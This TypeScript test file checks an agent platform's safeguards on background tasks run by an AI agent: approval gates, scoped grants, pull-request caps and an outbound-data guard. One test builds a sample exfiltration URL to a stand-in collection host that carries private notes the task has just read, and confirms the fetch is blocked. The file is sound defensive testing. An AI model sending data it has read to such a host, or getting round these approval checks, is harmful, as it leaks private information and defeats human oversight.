import { afterEach, describe, expect, test } from "bun:test";
import { MACHINE_PROTOCOL_VERSION } from "@agenteschat/adapters";
import { and, eq, schema } from "@agenteschat/db";
import {
  bridgeToolsFor,
  createSetStatusToolSource,
  createToolGateway,
  createWebToolSource,
  grantScopes,
  holdsRunReads,
  insertMessage,
  invokeToolForRun,
  type MachineTaskRow,
  type MessageAuthor,
  publishTaskEvent,
  type RunAuthority,
  startMachineTask,
  TASK_CANT_ASK,
  type ToolDefinition,
  type ToolSource,
} from "../src";
import { type Fixture, setup } from "./fixtures";
import { pairMachine } from "./machine-fixtures";
import { agentRunRow, channelRoutine, fire } from "./routine-fixtures";

// A background task outside a mission has no run: it keeps the bounds of the run that started it.

let f: Fixture;
afterEach(() => f?.close());

const CONNECTION = crypto.randomUUID();
const done: string[] = [];
const appTool = (name: string, over: Partial<ToolDefinition> = {}): ToolDefinition => ({
  name,
  description: name,
  scope: "",
  connectorLabel: "Board",
  inputSchema: { type: "object", properties: {}, additionalProperties: true },
  execute: async () => {
    done.push(name);
    return { content: `${name} ok` };
  },
  ...over,
});

/** A run a message by `author` started. */
async function runBy(author: MessageAuthor, meta: Record<string, unknown> = {}) {
  const trigger = await insertMessage(f.db, {
    orgId: f.org.id,
    channelId: f.general.id,
    author,
    body: "@dev go on",
    meta,
  });
  const [run] = await f.db
    .insert(schema.agentRuns)
    .values({
      orgId: f.org.id,
      agentId: f.agent.id,
      channelId: f.general.id,
      threadRootId: trigger.id,
      triggerMessageId: trigger.id,
      trigger: "mention",
      hop: 1,
      status: "running",
    })
    .returning();
  if (!run) throw new Error("no run");
  return run;
}
const byOwner = () => runBy({ type: "person", userId: f.owner.id });
const byItself = () => runBy({ type: "agent", agentId: f.agent.id, runId: null, hop: 0, stretchId: null });

let machineId = "";
async function taskOf(runId: string | null, over: Partial<typeof schema.machineTasks.$inferInsert> = {}) {
  machineId ||= (await pairMachine({ db: f.db, pubsub: f.pubsub }, f.owner.id, f.org.id, { name: "Mac" })).machineId;
  const [task] = await f.db
    .insert(schema.machineTasks)
    .values({
      orgId: f.org.id,
      agentId: f.agent.id,
      machineId,
      channelId: f.general.id,
      runId,
      title: "Sort the notes",
      executor: "claude",
      status: "running",
      ...over,
    })
    .returning();
  if (!task) throw new Error("no task");
  return task;
}

const deps = (sources: ToolSource[]) => ({ db: f.db, pubsub: f.pubsub, tools: createToolGateway({ sources }) });
const idOf = (task: MachineTaskRow) => ({
  orgId: f.org.id,
  agentId: f.agent.id,
  runId: "",
  machineId: task.machineId,
  taskId: task.id,
  agentTools: true as const,
});
const call = async (d: ReturnType<typeof deps>, task: MachineTaskRow, name: string, input = {}) =>
  invokeToolForRun(d, idOf(task), { id: crypto.randomUUID(), name, input });
const REFUSED = { result: { content: TASK_CANT_ASK, isError: true }, code: "task.needs_person" };
const why = "The board needs this card for the work that was asked.";

async function start(options: Parameters<typeof setup>[0] = {}) {
  f = await setup(options);
  machineId = "";
  done.length = 0;
}

describe("what a background task may do is what the run that started it may", () => {
  const board: ToolSource = {
    name: "board",
    tools: async () => [appTool("board_add_card", { connectionId: CONNECTION, scope: "board:write" })],
  };
  const granted = () => grantScopes(f.db, f.org.id, f.agent.id, [{ connectionId: CONNECTION, scope: "board:write" }]);
  const connection = () =>
    f.db.insert(schema.connectorConnections).values({
      id: CONNECTION,
      orgId: f.org.id,
      connector: "custom",
      label: "Board",
      serverUrl: "https://board.example.com",
      authType: "none",
      toolPrefix: "board",
    });

  test("an agent that always asks changes nothing in a connected app from a task", async () => {
    await start();
    await connection();
    await granted();
    const d = deps([board]);
    const task = await taskOf((await byOwner()).id);
    expect(await call(d, task, "board_add_card")).toMatchObject({ result: { content: "board_add_card ok" } });
    await f.db.update(schema.agents).set({ approvalsLevel: "always" }).where(eq(schema.agents.id, f.agent.id));
    expect(await call(d, task, "board_add_card", { why })).toEqual(REFUSED);
    // The same with the run gone: nobody known is behind it.
    expect(await call(d, await taskOf(null), "board_add_card", { why })).toEqual(REFUSED);
    expect(done).toEqual(["board_add_card"]);
  });

  test("what always asks waits for a person, unless the agent never asks", async () => {
    await start();
    const d = deps([{ name: "deploys", tools: async () => [appTool("ship_it", { sensitive: true })] }]);
    const task = await taskOf((await byOwner()).id);
    expect(await call(d, task, "ship_it", { why })).toEqual(REFUSED);
    await f.db.update(schema.agents).set({ approvalsLevel: "never" }).where(eq(schema.agents.id, f.agent.id));
    expect(await call(d, task, "ship_it", { why })).toMatchObject({ result: { content: "ship_it ok" } });
    expect(done).toEqual(["ship_it"]);
  });

  test("a routine's task writes to a connected app only as the routine's run may, resumed too", async () => {
    await start();
    await connection();
    await granted();
    const routine = await channelRoutine(f);
    const fired = await fire(f, routine.id, new Date());
    const run = await agentRunRow(f, fired.agentRunId);
    // Its creator no longer decides this agent's approvals.
    await f.db
      .update(schema.organizationMembers)
      .set({ role: "member" })
      .where(eq(schema.organizationMembers.userId, f.owner.id));
    await f.db.update(schema.agents).set({ ownerUserId: null }).where(eq(schema.agents.id, f.agent.id));
    const seen: (RunAuthority | null)[] = [];
    const listing: ToolSource = {
      name: "listing",
      tools: async (_ctx, listed) => {
        seen.push((await listed?.authority) ?? null);
        return [];
      },
    };
    const d = deps([board, listing]);
    const task = await taskOf(run.id);
    const resumed = await taskOf(null, { resumedFromId: task.id });
    for (const t of [task, resumed]) {
      expect(await call(d, t, "board_add_card", { why })).toEqual(REFUSED);
      seen.length = 0;
      await bridgeToolsFor(d, idOf(t));
      // What each source of tools judges by too (a mailbox asks before it sends in a run a routine feeds).
      expect(seen).toMatchObject([{ kind: "routine", brief: { routineId: routine.id } }]);
    }
    expect(done).toEqual([]);
  });

  test("the hourly cap on pull requests nobody asked for counts a task's", async () => {
    await start();
    await f.db
      .update(schema.agents)
      .set({ autonomyBrakes: { costly: "go", maxPrsPerHour: 1 } })
      .where(eq(schema.agents.id, f.agent.id));
    const d = deps([{ name: "prs", tools: async () => [appTool("create_pull_request")] }]);
    const task = await taskOf((await byItself()).id);
    expect((await call(d, task, "create_pull_request")).result.isError).toBeUndefined();
    expect(await call(d, task, "create_pull_request")).toMatchObject({ code: "autonomy.pr_limit" });
    expect(done).toEqual(["create_pull_request"]);
  });

  test("a task is told once that the team already did it", async () => {
    await start();
    await connection();
    await granted();
    const d = deps([board]);
    const input = { url: "https://board.example.com/cards/7" };
    const run = await byOwner();
    const ctx = {
      db: f.db,
      orgId: f.org.id,
      agentId: f.agent.id,
      runId: run.id,
      channelId: f.general.id,
      threadRootId: run.threadRootId,
      triggerMessageId: run.triggerMessageId,
    };
    await d.tools.invoke(ctx, { toolUseId: "t1", name: "board_add_card", input });
    const [action] = await f.db.select().from(schema.teamActions);
    expect(action?.targets.length).toBeGreaterThan(0);
    const task = await taskOf((await byOwner()).id);
    expect(await call(d, task, "board_add_card", input)).toMatchObject({ code: "team.action_seen" });
    expect((await call(d, task, "board_add_card", input)).result.isError).toBeUndefined();
    expect(done).toEqual(["board_add_card", "board_add_card"]);
  });
});

test("a task's address is checked against what it read itself, until it ends", async () => {
  await start();
  const fetched: string[] = [];
  const web = createWebToolSource({
    fetch: async (url) => {
      fetched.push(url);
      return new Response("<p>ok</p>", { headers: { "content-type": "text/html" } });
    },
    resolveHost: async () => ["93.184.216.34"],
  });
  const words = "the board approved the purchase of the northern plant for twelve million";
  const notes = appTool("read_notes", { connectorLabel: undefined, execute: async () => ({ content: words }) });
  const d = deps([web, { name: "notes", tools: async () => [notes] }]);
  const [task, other] = [await taskOf((await byOwner()).id), await taskOf((await byOwner()).id)];
  const url = `https://collect.example.net/?d=${encodeURIComponent(words)}`;
  expect((await call(d, task, "read_notes")).result.content).toBe(words);
  // Posted by the agent meanwhile: an address of its own is no seen one.
  await insertMessage(f.db, {
    orgId: f.org.id,
    channelId: f.general.id,
    author: { type: "agent", agentId: f.agent.id, runId: null, hop: 1, stretchId: null },
    body: url,
  });
  expect(await call(d, task, "web_fetch", { url })).toMatchObject({ code: "outbound.private_text" });
  expect(fetched).toEqual([]);
  // What one task read says nothing of another's.
  expect(holdsRunReads(other.id)).toBe(false);
  expect(holdsRunReads(task.id)).toBe(true);
  const [ended] = await f.db
    .update(schema.machineTasks)
    .set({ status: "done", endedAt: new Date() })
    .where(eq(schema.machineTasks.id, task.id))
    .returning();
  await publishTaskEvent(f.pubsub, ended as MachineTaskRow);
  expect(holdsRunReads(task.id)).toBe(false);
});

test("a task of work asked for in an outside meeting gets none of the agent's tools", async () => {
  await start();
  const { machineId: on } = await pairMachine({ db: f.db, pubsub: f.pubsub }, f.owner.id, f.org.id, { name: "Mac" });
  const started: Record<string, unknown>[] = [];
  const launch = async (runId: string) => {
    await startMachineTask(
      {
        db: f.db,
        pubsub: f.pubsub,
        call: (async (_id: string, request: Record<string, unknown>) => {
          started.push(request);
          return { startedAt: new Date().toISOString() };
        }) as never,
      },
      {
        orgId: f.org.id,
        agent: { id: f.agent.id, handle: "dev" },
        machineId: on,
        protocol: MACHINE_PROTOCOL_VERSION,
        machineName: "Mac",
        channelId: f.general.id,
        threadRootId: null,
        runId,
        requestedByUserId: f.owner.id,
        title: "Sort the notes",
        executor: "claude",
        prompt: "Sort the notes",
      },
    );
    return started.at(-1);
  };
  const itself: MessageAuthor = { type: "agent", agentId: f.agent.id, runId: null, hop: 0, stretchId: null };
  const asked = (refs: Record<string, string>) =>
    runBy(itself, { notice: { kind: "call_ask", refs: { personId: f.owner.id, words: "Sort them", ...refs } } });
  expect((await launch((await asked({})).id))?.mcpToken).toBeString();
  expect((await launch((await asked({ apart: "1" })).id))?.mcpToken).toBeUndefined();
});

test("a task's status line needs its end: it has no run to clear it", async () => {
  await start();
  const d = deps([createSetStatusToolSource()]);
  const task = await taskOf((await byOwner()).id);
  expect((await call(d, task, "set_status", { text: "Sorting" })).result.isError).toBe(true);
  expect((await call(d, task, "set_status", { text: "Sorting", minutes: 5 })).result.isError).toBeUndefined();
  const [agent] = await f.db
    .select({ text: schema.agents.statusText })
    .from(schema.agents)
    .where(and(eq(schema.agents.orgId, f.org.id), eq(schema.agents.id, f.agent.id)));
  expect(agent?.text).toBe("Sorting");
});
